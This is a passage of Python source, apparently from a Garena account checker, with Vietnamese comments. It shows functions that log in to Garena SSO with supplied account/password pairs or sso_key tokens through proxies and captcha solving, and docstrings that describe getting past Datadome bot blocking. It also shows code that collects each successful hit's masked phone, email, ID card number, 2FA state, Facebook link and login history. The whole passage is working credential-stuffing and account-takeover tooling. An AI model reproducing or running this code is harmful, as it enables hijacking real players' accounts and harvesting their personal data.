    if tn > to:
        out = dict(n)
        other = o
    elif to > tn:
        out = dict(o)
        other = n
    elif _richness(n, tn) > _richness(o, to):
        out = dict(n)
        other = o
    else:
        out = dict(o)
        other = n

    # merge scalar / non-empty từ other
    for k, v in other.items():
        if v in (None, "", [], {}):
            continue
        if k not in out or out.get(k) in (None, "", [], {}, 0):
            out[k] = v
        elif isinstance(v, (int, float)) and isinstance(out.get(k), (int, float)):
            if float(v) > float(out[k]):
                out[k] = v

    # list fields: luôn giữ bản dài hơn từ o hoặc n (tránh wipe ownedItemIdList)
    list_keys = set()
    for d in (o, n):
        for k, v in d.items():
            if isinstance(v, (list, tuple)):
                list_keys.add(k)
    for k in list_keys:
        ol = o.get(k) if isinstance(o.get(k), (list, tuple)) else []
        nl = n.get(k) if isinstance(n.get(k), (list, tuple)) else []
        if len(nl) > len(ol):
            out[k] = list(nl)
        elif ol:
            out[k] = list(ol)
        elif nl:
            out[k] = list(nl)

    # ints max cho counters
    for k in ("total_skins", "total_champs", "ss", "sss", "anime", "other", "cp"):
        try:
            ov = int(o.get(k) or 0)
            nv = int(n.get(k) or 0)
            out[k] = max(ov, nv, int(out.get(k) or 0))
        except Exception:
            pass
    if o.get("_skins_ok") or n.get("_skins_ok"):
        out["_skins_ok"] = True
    return out


def _safe_int_flag(v, default=0) -> int:
    try:
        if v is None or v is False:
            return default
        if v is True:
            return 1
        if isinstance(v, str) and not v.strip():
            return default
        return int(float(v))
    except Exception:
        return default


def _apply_acct_sec(result: dict, acct_sec: dict) -> None:
    """
    Merge account.garena.com security payload into a HIT result.
    QUAN TRỌNG: không ghi đè field tốt bằng chuỗi rỗng / 0 từ payload partial.
    """
    if not acct_sec or not isinstance(acct_sec, dict):
        return

    phone = acct_sec.get('masked_phone') or ''
    if _truthy_mask(phone):
        result['masked_phone'] = str(phone).strip()
        result['mobile_bound'] = True

    email = acct_sec.get('masked_email') or ''
    if _truthy_mask(email):
        result['masked_email'] = str(email).strip()

    ev = _safe_int_flag(acct_sec.get('email_v'), -1)
    if ev >= 0:
        # chỉ nâng email_v, không hạ 1→0 nếu payload thiếu
        try:
            cur = int(result.get('email_v') or 0)
        except Exception:
            cur = 0
        if ev > cur:
            result['email_v'] = ev
        elif 'email_v' not in result:
            result['email_v'] = ev
        if ev > 0:
            result['email_verified'] = True

    idc = acct_sec.get('idcard') or ''
    if _truthy_mask(idc):
        result['idcard'] = str(idc).strip()

    auth = _safe_int_flag(acct_sec.get('authenticator_enable'), -1)
    if auth > 0 or (auth == 0 and result.get('authenticator_enable') is None):
        if auth > 0 or not result.get('authenticator_enable'):
            if auth > 0:
                result['authenticator_enable'] = auth
            elif 'authenticator_enable' not in result:
                result['authenticator_enable'] = 0

    tsv = _safe_int_flag(acct_sec.get('two_step_verify'), -1)
    if tsv > 0:
        result['two_step_verify'] = tsv
    elif tsv == 0 and 'two_step_verify' not in result:
        result['two_step_verify'] = 0

    if acct_sec.get('country_code'):
        result['country_code'] = str(acct_sec.get('country_code', '')).strip()
    if acct_sec.get('acc_country'):
        result['acc_country'] = str(acct_sec.get('acc_country', '')).strip()
    if acct_sec.get('country'):
        c = str(acct_sec.get('country', '')).strip()
        if c and c.upper() not in {"UNKNOWN", "NONE", "NULL"}:
            result['country'] = c
    if acct_sec.get('fb_connected'):
        result['fb_linked'] = True
    fb_name = acct_sec.get('fb_account')
    if isinstance(fb_name, dict):
        # lấy uid trước khi convert name
        uid = _extract_fb_uid_from_obj(fb_name)
        if uid and not result.get('fb_uid'):
            result['fb_uid'] = uid
            result['fb_linked'] = True
        fb_name = fb_name.get('fb_username') or fb_name.get('name') or fb_name.get('username') or ''
    if fb_name and not str(fb_name).isdigit():
        result['fb_account_name'] = str(fb_name)
    # FB UUID từ account/init (ưu tiên giữ nếu đã có)
    for key in ('fb_uid_from_init', 'fb_uid', 'facebook_id', 'fb_id'):
        uid = _normalize_fb_uid(acct_sec.get(key))
        if uid:
            if not result.get('fb_uid'):
                result['fb_uid'] = uid
            result['fb_linked'] = True
            break

    sus = _safe_int_flag(acct_sec.get('suspicious'), -1)
    if sus > 0:
        result['suspicious'] = 1
    elif sus == 0 and 'suspicious' not in result:
        result['suspicious'] = 0

    if acct_sec.get('login_history'):
        # Ưu tiên list dài hơn / có data
        old = result.get('login_history') or []
        new = acct_sec['login_history']
        if not old or (isinstance(new, list) and len(new) >= len(old or [])):
            result['login_history'] = new
    if acct_sec.get('sensitive_ops'):
        old = result.get('sensitive_ops') or []
        new = acct_sec['sensitive_ops']
        if not old or (isinstance(new, list) and len(new) >= len(old or [])):
            result['sensitive_ops'] = new
    if acct_sec.get('init_ip') and not result.get('init_ip'):
        result['init_ip'] = acct_sec['init_ip']
    if acct_sec.get('username') and not result.get('username'):
        result['username'] = acct_sec.get('username', '')
    if acct_sec.get('nickname') and not result.get('nickname'):
        result['nickname'] = acct_sec.get('nickname', '')
    if acct_sec.get('uid') and not result.get('uid'):
        result['uid'] = acct_sec.get('uid')
    if acct_sec.get('password_set'):
        result['password_set'] = True
    if acct_sec.get('password_s') is not None:
        result['password_s'] = acct_sec.get('password_s')
        try:
            if int(acct_sec.get('password_s') or 0) > 0:
                result['password_set'] = True
        except Exception:
            pass
    if 'whitelistable' in acct_sec:
        result['whitelistable'] = bool(acct_sec.get('whitelistable'))
    if acct_sec.get('shell') is not None:
        try:
            sh = int(acct_sec.get('shell') or 0)
            if sh and not result.get('shells'):
                result['shells'] = sh
            elif sh > int(result.get('shells') or 0):
                result['shells'] = sh
        except Exception:
            pass
    if acct_sec.get('signature') is not None and not result.get('signature'):
        result['signature'] = acct_sec.get('signature') or ''
    if acct_sec.get('avatar') and not result.get('avatar'):
        result['avatar'] = acct_sec.get('avatar')
    if acct_sec.get('account_status') is not None:
        result['account_status'] = acct_sec.get('account_status')
    if acct_sec.get('mobile_binding_status') is not None:
        result['mobile_binding_status'] = acct_sec.get('mobile_binding_status')
        try:
            if int(acct_sec.get('mobile_binding_status') or 0) > 0:
                result['mobile_bound'] = True
        except Exception:
            pass
    if acct_sec.get('email_verified_time'):
        result['email_verified_time'] = acct_sec.get('email_verified_time')
        result['email_verified'] = True
    if 'email_verify_available' in acct_sec:
        result['email_verify_available'] = bool(acct_sec.get('email_verify_available'))
    if 'whitelist_suspicious' in acct_sec:
        result['whitelist_suspicious'] = int(acct_sec.get('whitelist_suspicious') or 0)
        if result['whitelist_suspicious']:
            result['suspicious'] = 1

    # Suy luận binding từ mask sau merge
    if _truthy_mask(result.get('masked_phone')):
        result['mobile_bound'] = True
    if _truthy_mask(result.get('masked_email')) and int(result.get('email_v') or 0) > 0:
        result['email_verified'] = True


def _cookie_get_ci(sess, name: str) -> str:
    """Case-insensitive cookie lookup from a requests session."""
    if sess is None or not name:
        return ""
    want = name.lower()
    try:
        for c in sess.cookies:
            if str(getattr(c, "name", "") or "").lower() == want:
                val = str(getattr(c, "value", "") or "").strip()
                if val:
                    return val
    except Exception:
        pass
    try:
        val = sess.cookies.get(name)
        if val:
            return str(val).strip()
    except Exception:
        pass
    return ""


def _pull_session_key_from_text(text: str) -> str:
    """Extract session_key=... from a URL / redirect / free-form string."""
    if not text:
        return ""
    m = re.search(r"(?:session_key|sessionKey)=([^&\s#;\"']+)", str(text), re.I)
    if m:
        return urllib.parse.unquote(m.group(1)).strip()
    return ""


def _extract_session_key_from_response(resp, sess=None) -> str:
    """
    Pull session_key from JSON body / redirect_uri / Set-Cookie / cookie jar / Location.

    Real universal/login 200 body shape (observed):
      {"redirect_uri": "https://account.garena.com/?session_key=HEX...", "id": "..."}
    Cookie may only have sso_key — session_key lives in redirect_uri.
    """
    if resp is None and sess is None:
        return ""
    candidates = []

    if resp is not None:
        # JSON body — top-level keys + nested redirect_uri / any string with session_key=
        try:
            data = resp.json()
            if isinstance(data, dict):
                for k in ("session_key", "sessionKey", "session"):
                    v = data.get(k)
                    if v is not None and str(v).strip():
                        candidates.append(str(v).strip())
                # CRITICAL: session_key is often only inside redirect_uri query string
                for k in ("redirect_uri", "redirectUri", "url", "location", "next"):
                    sk = _pull_session_key_from_text(data.get(k) or "")
                    if sk:
                        candidates.append(sk)
                # Scan remaining string values defensively
                for v in data.values():
                    if isinstance(v, str) and "session_key=" in v.lower():
                        sk = _pull_session_key_from_text(v)
                        if sk:
                            candidates.append(sk)
        except Exception:
            pass

        # Location / redirect URL header
        try:
            loc = resp.headers.get("Location") or resp.headers.get("location") or ""
            sk = _pull_session_key_from_text(loc)
            if sk:
                candidates.append(sk)
        except Exception:
            pass

        # Set-Cookie header(s)
        try:
            raw_sc = []
            if hasattr(resp.headers, "getlist"):
                raw_sc = resp.headers.getlist("Set-Cookie") or []
            if not raw_sc:
                sc = resp.headers.get("Set-Cookie") or resp.headers.get("set-cookie") or ""
                if sc:
                    raw_sc = [sc]
            for sc in raw_sc:
                m = re.search(r"(?:^|[,;\s])session_key=([^;,\s]+)", sc, re.I)
                if m:
                    candidates.append(urllib.parse.unquote(m.group(1)).strip())
        except Exception:
            pass

        # Raw body text fallback
        try:
            sk = _pull_session_key_from_text(getattr(resp, "text", "") or "")
            if sk:
                candidates.append(sk)
        except Exception:
            pass

    # Cookie jar
    if sess is not None:
        for name in ("session_key", "sessionKey"):
            v = _cookie_get_ci(sess, name)
            if v:
                candidates.append(v)

    for c in candidates:
        c = (c or "").strip().strip('"').strip("'")
        # Prefer real session keys (typically 64 hex); skip bare "sso_key" cookie noise only if empty
        if c and c.lower() not in {"null", "none", "undefined", "0"}:
            return c
    return ""


def _user_info_is_valid(ui) -> bool:
    """True when account/init returned a real profile (even if all bindings empty)."""
    if not isinstance(ui, dict) or not ui:
        return False
    if ui.get("uid") or ui.get("user_id") or ui.get("username") or ui.get("nickname"):
        return True
    # Acc trắng vẫn có shape profile; error_session thì user_info rỗng/không có key này
    profile_keys = (
        "mobile_no", "email", "email_v", "acc_country", "country", "country_code",
        "authenticator_enable", "two_step_verify_enable", "is_fbconnect_enabled",
        "idcard", "shell", "shells", "password_set", "create_time", "timestamp",
    )
    return any(k in ui for k in profile_keys)


def _parse_account_init_payload(data) -> dict:
    """Parse account/init JSON → security dict. Empty if auth failed / profile missing."""
    if not isinstance(data, dict) or not data:
        return {}
    err = data.get("error") or data.get("error_code") or data.get("error_msg")
    # error_session / invalid key → reject
    if err:
        err_s = str(err).strip().lower()
        if err_s and err_s not in {"0", "ok", "success", "none", "null"}:
            return {}
    ui = data.get("user_info")
    if ui is None and isinstance(data.get("data"), dict):
        ui = data.get("data", {}).get("user_info") or data.get("data")
    if not _user_info_is_valid(ui):
        return {}

    info = {}
    # phone: mobile_no / mobile / phone / display_mobile_no
    phone = (
        ui.get("mobile_no")
        or ui.get("mobile")
        or ui.get("phone")
        or ui.get("display_mobile_no")
        or ""
    )
    cc = ui.get("country_code", "") or ui.get("mobile_country_code", "") or ""
    phone_s = str(phone).strip() if phone is not None else ""
    if phone_s and re.sub(r"[\s\*xX\#\-]", "", phone_s):
        if phone_s.startswith("+"):
            info["masked_phone"] = phone_s
        elif cc:
            info["masked_phone"] = f"+{cc} {phone_s}"
        else:
            info["masked_phone"] = phone_s
    else:
        info["masked_phone"] = ""

    email = ui.get("email") or ui.get("email_address") or ui.get("masked_email") or ""
    info["masked_email"] = str(email).strip() if email else ""
    info["email_v"] = _safe_int_flag(ui.get("email_v") if "email_v" in ui else ui.get("email_verified"), 0)
    if ui.get("email_verified") and not info["email_v"]:
        info["email_v"] = 1
    info["idcard"] = str(ui.get("idcard") or ui.get("id_card") or ui.get("cmnd") or "").strip()
    info["authenticator_enable"] = _safe_int_flag(
        ui.get("authenticator_enable") if "authenticator_enable" in ui else ui.get("authenticator_enabled"), 0
    )
    info["two_step_verify"] = _safe_int_flag(
        ui.get("two_step_verify_enable")
        if "two_step_verify_enable" in ui
        else (ui.get("two_step_verify") if "two_step_verify" in ui else ui.get("two_step_verify_status")),
        0,
    )
    info["fb_connected"] = bool(
        ui.get("is_fbconnect_enabled")
        or ui.get("fb_connected")
        or ui.get("facebook_connected")
        or ui.get("fb_bound")
    )
    # fb_account may be str OR dict {"fb_uid","fb_username",...}
    fb_acc = ui.get("fb_account") or ui.get("facebook") or ui.get("fb_info") or ui.get("facebook_account")
    if isinstance(fb_acc, dict):
        info["fb_account"] = (
            fb_acc.get("fb_username")
            or fb_acc.get("name")
            or fb_acc.get("fb_name")
            or fb_acc.get("username")
            or ""
        )
        uid = _extract_fb_uid_from_obj(fb_acc) or _normalize_fb_uid(
            fb_acc.get("fb_uid") or fb_acc.get("facebook_id") or fb_acc.get("fb_id")
            or fb_acc.get("uid") or fb_acc.get("id")
        )
        if uid:
            info["fb_uid_from_init"] = uid
        if not info["fb_connected"] and (uid or info["fb_account"]):
            info["fb_connected"] = True
    elif fb_acc:
        # string: username hoặc numeric uid
        uid = _normalize_fb_uid(fb_acc)
        if uid:
            info["fb_uid_from_init"] = uid
            info["fb_connected"] = True
            info["fb_account"] = ""
        else:
            info["fb_account"] = str(fb_acc)
    else:
        info["fb_account"] = ""
    # top-level fb id fields
    if not info.get("fb_uid_from_init"):
        for k in ("fb_uid", "facebook_id", "fb_id", "facebook_uid", "fbUid"):
            uid = _normalize_fb_uid(ui.get(k))
            if uid:
                info["fb_uid_from_init"] = uid
                info["fb_connected"] = True
                break
    info["acc_country"] = ui.get("acc_country") or ""
    info["country"] = ui.get("country") or ""
    info["country_code"] = str(ui.get("country_code") or "").strip()
    info["suspicious"] = 1 if ui.get("suspicious") else 0
    info["init_ip"] = data.get("init_ip", "") or ""
    # password_s > 0 ⇒ có mật khẩu (TCP 342 hay miss)
    try:
        pw_s = int(ui.get("password_s") or 0)
    except Exception:
        pw_s = 0
    if pw_s > 0:
        info["password_set"] = True
        info["password_s"] = pw_s
    if ui.get("nickname"):
        info["nickname"] = ui.get("nickname")
    if ui.get("shell") is not None:
        info["shell"] = ui.get("shell")
    if "whitelistable" in ui:
        info["whitelistable"] = bool(ui.get("whitelistable"))
    elif "whitelistable" in data:
        info["whitelistable"] = bool(data.get("whitelistable"))
    if ui.get("username"):
        info["username"] = ui.get("username")
    if ui.get("uid") is not None:
        info["uid"] = ui.get("uid")
    elif ui.get("user_id") is not None:
        info["uid"] = ui.get("user_id")
    # Hidden profile fields (from account.garena.com JS surface + init dump)
    if ui.get("signature") is not None:
        info["signature"] = str(ui.get("signature") or "").strip()
    if ui.get("avatar"):
        info["avatar"] = str(ui.get("avatar") or "").strip()
    if ui.get("status") is not None:
        try:
            info["account_status"] = int(ui.get("status"))
        except Exception:
            info["account_status"] = ui.get("status")
    if ui.get("mobile_binding_status") is not None:
        try:
            info["mobile_binding_status"] = int(ui.get("mobile_binding_status"))
        except Exception:
            info["mobile_binding_status"] = ui.get("mobile_binding_status")
    if ui.get("email_verified_time"):
        try:
            evt = int(ui.get("email_verified_time") or 0)
            if evt > 0:
                info["email_verified_time"] = evt
        except Exception:
            pass
    if "email_verify_available" in ui:
        info["email_verify_available"] = bool(ui.get("email_verify_available"))

    raw_hist = data.get("login_history") or []
    hist = []
    for h in raw_hist[:10]:
        if not isinstance(h, dict):
            continue
        ts = _norm_unix_ts(h.get("timestamp", 0) or h.get("login_time", 0) or 0)
        dt_str = _safe_fromtimestamp(ts, '%d-%m-%Y %H:%M') if ts else ''
        hist.append({
            "ip": h.get("ip", ""),
            "country": h.get("country", ""),
            "game": h.get("source", "") or h.get("game_name", "") or h.get("app_name", ""),
            "time": dt_str,
            "ts": ts,
        })
    info["login_history"] = hist

    raw_ops = data.get("sensitive_operation") or []
    ops = []
    for op in raw_ops[:5]:
        if not isinstance(op, dict):
            continue
        ts = _norm_unix_ts(op.get("timestamp", 0) or op.get("operation_time", 0) or op.get("op_time", 0) or 0)
        dt_str = _safe_fromtimestamp(ts, '%d-%m-%Y %H:%M') if ts else ''
        ops.append({
            "type": op.get("operation", "") or op.get("operation_type", "") or op.get("op_type", ""),
            "ip": op.get("ip", ""),
            "time": dt_str,
        })
    info["sensitive_ops"] = ops
    return info


def _set_session_key_cookies(sess, session_key: str) -> None:
    if sess is None or not session_key:
        return
    for domain in (".garena.com", "account.garena.com", "sso.garena.com"):
        try:
            sess.cookies.set("session_key", session_key, domain=domain)
        except Exception:
            pass
    try:
        sess.cookies.set("session_key", session_key)
    except Exception:
        pass


def _account_whitelist_probe(sess, session_key: str, ua: str) -> dict:
    """
    GET /api/account/whitelist_user (from account.garena.com SPA JS).
    Live: returns {\"suspicious\": bool} — cross-check risk flag.
    """
    if not HAS_REQUESTS or sess is None or not session_key:
        return {}
    try:
        resp = sess.get(
            "https://account.garena.com/api/account/whitelist_user",
            params={"session_key": session_key},
            headers={
                "User-Agent": ua,
                "Accept": "application/json, text/plain, */*",
                "Referer": "https://account.garena.com/",
            },
            verify=False,
            timeout=min(6, _ACCT_SEC_HTTP_TIMEOUT),
        )
        if resp.status_code != 200:
            return {}
        data = resp.json()
        if not isinstance(data, dict) or data.get("error"):
            return {}
        out = {}
        if "suspicious" in data:
            out["whitelist_suspicious"] = 1 if data.get("suspicious") else 0
        return out
    except Exception:
        return {}


def _account_init_with_session_key(sess, session_key: str, ua: str) -> dict:
    """
    Call account/init the stable way: ?session_key=... (public PHP checkers).
    Also try cookie-only as fallback.
    After init OK: probe whitelist_user (hidden SPA path).
    NOTE: never call /api/account/logout — it rotates session_key.
    """
    if not HAS_REQUESTS or sess is None or not session_key:
        return {}
    session_key = str(session_key).strip()
    if not session_key:
        return {}

    # UA: prefer given, fallback desktop 1 lần (tránh spam request)
    uas = []
    for u in (ua, _random_desktop_browser_ua()):
        if u and u not in uas:
            uas.append(u)

    url = "https://account.garena.com/api/account/init"
    strategies = (
        {"session_key": session_key},  # query param — most reliable
        None,                          # cookie only
    )

    for try_ua in uas:
        headers = {
            "User-Agent": try_ua,
            "Accept": "application/json, text/plain, */*",
            "Referer": "https://account.garena.com/",
            "Origin": "https://account.garena.com",
            "X-Requested-With": "XMLHttpRequest",
        }
        _set_session_key_cookies(sess, session_key)

        for params in strategies:
            for attempt in range(2):
                try:
                    resp = sess.get(
                        url,
                        params=params,
                        headers=headers,
                        verify=False,
                        timeout=_ACCT_SEC_HTTP_TIMEOUT,
                    )
                    if resp.status_code in (403, 429, 502, 503):
                        time.sleep(0.3 * (attempt + 1))
                        continue
                    if resp.status_code != 200:
                        break
                    try:
                        data = resp.json()
                    except Exception:
                        break
                    info = _parse_account_init_payload(data)
                    if info:
                        wl = _account_whitelist_probe(sess, session_key, try_ua)
                        if wl:
                            info.update(wl)
                            if wl.get("whitelist_suspicious"):
                                info["suspicious"] = 1
                        return info
                    err = ""
                    if isinstance(data, dict):
                        err = str(data.get("error") or data.get("error_code") or "")
                    # key chết → bỏ UA/strategy này
                    if "session" in err.lower() or "auth" in err.lower() or "login" in err.lower():
                        break
                except Exception:
                    time.sleep(0.2 * (attempt + 1))
                    continue
    return {}


def _exchange_sso_key_for_session(sess, sso_key: str, ua: str) -> str:
    """
    sso.garena.com/api/universal/login → session_key.
    Accept HTTP 200 and redirect 302/303 (SSO success often redirects).
    """
    if not HAS_REQUESTS or sess is None or not sso_key:
        return ""
    sso_key = str(sso_key).strip()
    if not sso_key:
        return ""
    headers = {
        "User-Agent": ua,
        "Accept": "application/json, text/plain, */*",
        "Referer": "https://account.garena.com/",
    }
    params = {
        "app_id": "10100",
        "sso_key": sso_key,
        "redirect_uri": "https://account.garena.com/",
        "format": "json",
        "id": str(int(time.time() * 1000)),
    }
    try:
        resp = sess.get(
            "https://sso.garena.com/api/universal/login",
            headers=headers,
            params=params,
            verify=False,
            timeout=_ACCT_SEC_HTTP_TIMEOUT,
            allow_redirects=False,
        )
        if resp.status_code not in (200, 301, 302, 303, 307, 308):
            return ""
        sk = _extract_session_key_from_response(resp, sess)
        if sk:
            return sk
        # One-hop follow when redirect didn't put key in Location text
        if resp.status_code in (301, 302, 303, 307, 308):
            loc = resp.headers.get("Location") or resp.headers.get("location") or ""
            if loc:
                try:
                    if loc.startswith("/"):
                        loc = urllib.parse.urljoin("https://sso.garena.com/", loc)
                    resp2 = sess.get(
                        loc,
                        headers=headers,
                        verify=False,
                        timeout=_ACCT_SEC_HTTP_TIMEOUT,
                        allow_redirects=True,
                    )
                    sk = _extract_session_key_from_response(resp2, sess)
                    if sk:
                        return sk
                except Exception:
                    pass
        return _cookie_get_ci(sess, "session_key")
    except Exception:
        return ""


def _garena_aes_encode_password(md5_hex: str, v1: str, v2: str) -> str:
    """
    Match PHP EnCode used by public Garena checkers:
      key = sha256_hex(sha256_hex(md5 + v1) + v2)
      AES-256-ECB(hex2bin(md5), hex2bin(key)) → first 16 ciphertext bytes as hex
    """
    try:
        md5_hex = str(md5_hex).strip().lower()
        v1 = str(v1)
        v2 = str(v2)
        if len(md5_hex) != 32:
            return ""
        inner = hashlib.sha256(f"{md5_hex}{v1}".encode("utf-8")).hexdigest()
        key_hex = hashlib.sha256(f"{inner}{v2}".encode("utf-8")).hexdigest()
        key = bytes.fromhex(key_hex)
        plaintext = bytes.fromhex(md5_hex)
        # PKCS#7 pad (OpenSSL default) — 16-byte block → 32-byte ciphertext
        pad_len = 16 - (len(plaintext) % 16)
        padded = plaintext + bytes([pad_len] * pad_len)
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        encryptor = Cipher(algorithms.AES(key), modes.ECB()).encryptor()
        ct = encryptor.update(padded) + encryptor.finalize()
        return ct[:16].hex()
    except Exception:
        return ""


def _password_login_session_key(account: str, password: str, proxy=None, sess=None,
                                max_captcha: int = 2) -> str:
    """
    Password SSO for Account Center (app_id=10100):
      prelogin → AES password → login → session_key
    Used when TCP sso_key exchange fails or CAPTCHA HTTP HIT path.
    """
    if not HAS_REQUESTS or not account or not password:
        return ""
    if sess is None:
        sess = _get_http_session(proxy)
    if sess is None:
        return ""
    ua = _random_desktop_browser_ua()
    md5pw = hashlib.md5(password.encode("utf-8")).hexdigest()
    headers = {
        "User-Agent": ua,
        "Accept": "application/json, text/plain, */*",
        "Referer": "https://account.garena.com/",
    }

    for attempt in range(max_captcha + 1):
        captcha_key = captcha = ""
        if attempt > 0:
            try:
                ckey, ctext = _solve_garena_captcha(proxy_dict=_get_http_proxies(proxy))
            except Exception:
                ckey, ctext = "", ""
            if not ckey or not ctext:
                continue
            captcha_key, captcha = ckey, ctext
        try:
            pre_params = {
                "account": account,
                "format": "json",
                "id": str(int(time.time() * 1000)),
                "app_id": "10100",
            }
            if captcha_key:
                pre_params["captcha_key"] = captcha_key
                pre_params["captcha"] = captcha
            pre = sess.get(
                "https://sso.garena.com/api/prelogin",
                params=pre_params,
                headers=headers,
                verify=False,
                timeout=_ACCT_SEC_HTTP_TIMEOUT,
            )
            if pre.status_code != 200:
                continue
            try:
                pdata = pre.json()
            except Exception:
                continue
            if not isinstance(pdata, dict):
                continue
            err = str(pdata.get("error") or pdata.get("error_code") or "")
            if err in ("error_captcha", "error_require_captcha", "require_captcha"):
                continue
            v1, v2 = pdata.get("v1"), pdata.get("v2")
            if not v1 or not v2:
                # Fall back: some endpoints still accept raw MD5
                enc_pw = md5pw
            else:
                enc_pw = _garena_aes_encode_password(md5pw, str(v1), str(v2))
                if not enc_pw:
                    enc_pw = md5pw

            login = sess.get(
                "https://sso.garena.com/api/login",
                params={
                    "account": account,
                    "password": enc_pw,
                    "format": "json",
                    "id": str(int(time.time() * 1000)),
                    "app_id": "10100",
                    "redirect_uri": "https://account.garena.com/",
                },
                headers=headers,
                verify=False,
                timeout=_ACCT_SEC_HTTP_TIMEOUT,
                allow_redirects=False,
            )
            if login.status_code not in (200, 301, 302, 303, 307, 308):
                continue
            sk = _extract_session_key_from_response(login, sess)
            if sk:
                return sk
            # JSON error may still carry session_key on partial success
            try:
                j = login.json()
                if isinstance(j, dict):
                    err2 = str(j.get("error") or "")
                    if err2 in ("error_captcha", "error_require_captcha", "require_captcha"):
                        continue
                    if j.get("session_key"):
                        return str(j.get("session_key")).strip()
            except Exception:
                pass
        except Exception:
            continue
    return ""


def _fetch_account_security(sso_key: str = "", proxy=None, retries: int = None,
                            account: str = None, password: str = None,
                            alt_keys: list = None) -> dict:
    """
    Fetch masked phone, email, CCCD, 2FA from account.garena.com.
    Multi-strategy: init(sso_key) → universal redirect_uri → alt keys → password.
    """
    if not HAS_REQUESTS:
        return {}
    sso_key = (sso_key or "").strip()
    alts = [str(k).strip() for k in (alt_keys or []) if k and str(k).strip()]
    if not sso_key and not alts and not (account and password):
        return {}
    attempts = _ACCT_SEC_RETRIES if retries is None else max(0, int(retries))
    for attempt in range(attempts + 1):
        if attempt:
            _invalidate_http_session(proxy)
        info = _fetch_account_security_once(
            sso_key, proxy, account=account, password=password, alt_keys=alts,
        )
        if info:
            return info
        if attempt < attempts:
            time.sleep(0.35 * (attempt + 1))
    return {}


def _fetch_account_security_once(sso_key: str = "", proxy=None,
                                 account: str = None, password: str = None,
                                 alt_keys: list = None) -> dict:
    """
    Single multi-strategy attempt (order proven live):
      1) init?session_key=<sso_key|278 token>   ← sso_key works as session_key
      2) universal/login → parse redirect_uri.session_key → init
      3) password prelogin AES (often Datadome-blocked without residential proxy)
    Only returns dict when user_info is valid (no false-OK empty profile).
    """
    if not HAS_REQUESTS:
        return {}
    sso_key = (sso_key or "").strip()
    candidates = []
    for k in [sso_key] + list(alt_keys or []):
        k = (k or "").strip()
        if k and k not in candidates:
            candidates.append(k)
    if not candidates and not (account and password):
        return {}
    try:
        sess = _get_http_session(proxy)
        if sess is None:
            return {}
        ua = _random_android_browser_ua()
        best = {}

        def _keep(info: dict) -> dict:
            """Giữ payload giàu field nhất (phone/email/…)."""
            nonlocal best
            if not info:
                return best
            if not best:
                best = info
                return best
            score_keys = (
                "masked_phone", "masked_email", "idcard", "authenticator_enable",
                "two_step_verify", "fb_connected", "login_history", "password_set",
            )
            def _sc(d):
                s = 0
                if _truthy_mask(d.get("masked_phone")):
                    s += 3
                if _truthy_mask(d.get("masked_email")):
                    s += 3
                if _truthy_mask(d.get("idcard")):
                    s += 2
                if d.get("authenticator_enable"):
                    s += 1
                if d.get("two_step_verify"):
                    s += 1
                if d.get("fb_connected"):
                    s += 1
                if d.get("login_history"):
                    s += 1
                if d.get("password_set"):
                    s += 1
                return s
            if _sc(info) >= _sc(best):
                # merge non-empty into best
                merged = dict(best)
                for k, v in info.items():
                    if v in (None, "", [], {}):
                        continue
                    if k not in merged or merged.get(k) in (None, "", [], {}, 0):
                        merged[k] = v
                    elif k in ("masked_phone", "masked_email", "idcard") and _truthy_mask(v):
                        merged[k] = v
                best = merged
            return best

        # 1) Direct init with each candidate key (fastest path — no Datadome on prelogin)
        for key in candidates:
            info = _account_init_with_session_key(sess, key, ua)
            _keep(info)
            # đủ phone+email hoặc full profile → trả luôn
            if best and (
                (_truthy_mask(best.get("masked_phone")) and _truthy_mask(best.get("masked_email")))
                or best.get("login_history")
            ):
                return best

        # 2) universal/login exchange — mọi candidate (sso_key + session_token)
        for key in candidates:
            sk = _exchange_sso_key_for_session(sess, key, ua)
            if sk and sk not in candidates:
                info = _account_init_with_session_key(sess, sk, ua)
                _keep(info)
                if best and _truthy_mask(best.get("masked_phone")) and _truthy_mask(best.get("masked_email")):
                    return best
            try:
                try:
                    sess.cookies.set("sso_key", key, domain=".garena.com")
                except Exception:
                    pass
                resp = sess.get(
                    "https://sso.garena.com/api/universal/login",
                    headers={"User-Agent": ua, "Accept": "application/json, text/plain, */*"},
                    params={
                        "app_id": "10100",
                        "sso_key": key,
                        "redirect_uri": "https://account.garena.com/",
                        "format": "json",
                        "id": str(int(time.time() * 1000)),
                    },
                    verify=False,
                    timeout=_ACCT_SEC_HTTP_TIMEOUT,
                    allow_redirects=True,
                )
                sk2 = _extract_session_key_from_response(resp, sess)
                if sk2:
                    info = _account_init_with_session_key(sess, sk2, ua)
                    _keep(info)
            except Exception:
                pass

        if best:
            return best

        # 3) Password SSO fallback (may hit Datadome 403 on bare IP)
        if account and password:
            # invalidate then fresh session for password path
            try:
                _invalidate_http_session(proxy)
            except Exception:
                pass
            sess2 = _get_http_session(proxy) or sess
            sk = _password_login_session_key(
                account, password, proxy=proxy, sess=sess2, max_captcha=3,
            )
            if sk:
                info = _account_init_with_session_key(sess2, sk, _random_desktop_browser_ua())
                _keep(info)

        return best
    except Exception:
        return {}


def _fetch_account_info_with_retry(sock, session_key: bytes, retries: int = None) -> dict:
    """Retry CMD 342 when bulk load causes transient TCP timeouts."""
    attempts = _TCP_INFO_RETRIES if retries is None else max(0, int(retries))
    for attempt in range(attempts + 1):
        info = _fetch_account_info(sock, session_key)
        if info:
            return info
        if attempt < attempts:
            time.sleep(0.2 * (attempt + 1))
    return {}


def _fetch_uac_country(sso_key: str, proxy=None) -> str:
    """Fetch UAC country code from shop.garena.sg using sso_key, bypassing Datadome block."""
    if not HAS_REQUESTS or not sso_key:
        return ""
    try:
        import time
        sess = _get_http_session(proxy)
        sess.cookies.set('sso_key', sso_key)
        token_url = "https://authgop.garena.com/oauth/token/grant"
        token_headers = {
            "User-Agent": _random_desktop_browser_ua(),
            "Content-Type": "application/x-www-form-urlencoded"
        }
        token_data = f"client_id=10017&response_type=token&redirect_uri=https%3A%2F%2Fshop.garena.sg%2F%3Fapp%3D100082&format=json&id={int(time.time() * 1000)}"
        token_resp = sess.post(token_url, headers=token_headers, data=token_data, timeout=5, verify=False)
        access_token = token_resp.json().get('access_token')
        if access_token:
            inspect_url = "https://shop.garena.sg/api/auth/inspect_token"
            inspect_resp = sess.post(inspect_url, json={'token': access_token}, timeout=5, verify=False)
            uac = inspect_resp.json().get('uac')
            if uac:
                return str(uac).strip().upper()
    except Exception:
        pass
    return ""

# ── Liên Quân skin ID classification ──────────────────────────────────────────
SKIN_SS = {
